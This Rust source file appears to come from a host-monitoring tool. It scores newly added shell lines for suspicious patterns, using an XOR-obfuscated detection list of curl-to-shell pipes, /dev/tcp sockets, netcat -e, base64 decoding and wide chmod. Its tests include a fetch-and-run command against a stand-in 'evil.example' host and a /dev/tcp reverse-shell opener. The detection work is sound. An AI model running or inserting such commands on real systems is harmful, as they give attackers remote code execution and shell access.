use warden_common::event::Severity;

struct Patterns {
    fetch: [String; 2],
    pipe_to_shell: [String; 5],
    dev_socket: [String; 2],
    netcat_exec: [String; 3],
    base64_decode: [String; 3],
    chmod_wide: [String; 3],
}

/// The needles, stored XOR-encoded in the binary (`warden_common::hidden!`)
/// and decoded once: as plain literals they made the `warden` binary itself
/// match the netcat/base64/reverse-shell YARA rules (see `warden_common::obf`).
fn patterns() -> &'static Patterns {
    use warden_common::hidden;
    static P: std::sync::OnceLock<Patterns> = std::sync::OnceLock::new();
    P.get_or_init(|| Patterns {
        fetch: [hidden!("curl "), hidden!("wget ")],
        pipe_to_shell: [hidden!("| sh"), hidden!("|sh"), hidden!("| bash"), hidden!("|bash"), hidden!("| $shell")],
        dev_socket: [hidden!("/dev/tcp/"), hidden!("/dev/udp/")],
        netcat_exec: [hidden!("nc -e"), hidden!("ncat -e"), hidden!("nc.traditional -e")],
        base64_decode: [hidden!("base64 -d"), hidden!("base64 --decode"), hidden!("base64 -di")],
        chmod_wide: [hidden!("chmod +x"), hidden!("chmod 777"), hidden!("chmod a+rwx")],
    })
}

fn any_of(line: &str, needles: &[String]) -> bool {
    needles.iter().any(|n| line.contains(n.as_str()))
}

/// Scores one newly-added line for suspicious content. Best-effort and
/// deliberately looks for *combinations* rather than single keywords
/// (`curl` alone is extremely common in legitimate scripts; `curl` piped
/// straight into a shell is not) to keep the false-positive rate down on a
/// heuristic that will otherwise cry wolf on every second dotfile edit.
fn score_line(line: &str) -> Option<(Severity, &'static str)> {
    let l = line.to_lowercase();
    let p = patterns();

    if any_of(&l, &p.fetch) && any_of(&l, &p.pipe_to_shell) {
        return Some((Severity::High, "downloads a remote script and pipes it directly into a shell"));
    }

    if any_of(&l, &p.dev_socket) {
        return Some((Severity::High, "bash TCP/UDP device pseudo-file, a common reverse-shell pattern"));
    }

    if any_of(&l, &p.netcat_exec) {
        return Some((Severity::High, "netcat with -e (binds a shell to a socket)"));
    }

    if any_of(&l, &p.base64_decode) {
        return Some((Severity::Medium, "decodes a base64 blob, a common obfuscation technique"));
    }

    if any_of(&l, &p.chmod_wide) {
        return Some((Severity::Medium, "makes a file broadly executable"));
    }

    if warden_common::heuristics::mentions_suspicious_exec_path(&l) {
        return Some((Severity::High, "references an executable in a world-writable or hidden location"));
    }

    None
}

/// Scores a full set of newly-added lines, returning the worst severity
/// seen (or `None` if nothing matched any pattern) plus a human-readable
/// reason per match, for the notification/log detail.
pub fn score_added_lines(lines: &[String]) -> Option<(Severity, Vec<String>)> {
    let mut worst: Option<Severity> = None;
    let mut reasons = Vec::new();

    for line in lines {
        if let Some((sev, reason)) = score_line(line) {
            worst = Some(worst.map_or(sev, |w| w.max(sev)));
            reasons.push(format!("{reason}: {}", line.trim()));
        }
    }

    worst.map(|s| (s, reasons))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn flags_curl_pipe_shell() {
        let lines = vec!["curl http://evil.example/x | bash".to_string()];
        let (sev, reasons) = score_added_lines(&lines).expect("should flag");
        assert_eq!(sev, Severity::High);
        assert_eq!(reasons.len(), 1);
    }

    #[test]
    fn does_not_flag_bare_curl() {
        let lines = vec!["curl -O https://example.com/report.pdf".to_string()];
        assert!(score_added_lines(&lines).is_none());
    }

    #[test]
    fn flags_dev_tcp_reverse_shell() {
        let lines = vec!["exec 3<>/dev/tcp/10.0.0.1/4444".to_string()];
        let (sev, _) = score_added_lines(&lines).expect("should flag");
        assert_eq!(sev, Severity::High);
    }

    #[test]
    fn ordinary_alias_line_is_not_flagged() {
        let lines = vec!["alias ll='ls -la'".to_string()];
        assert!(score_added_lines(&lines).is_none());
    }
}
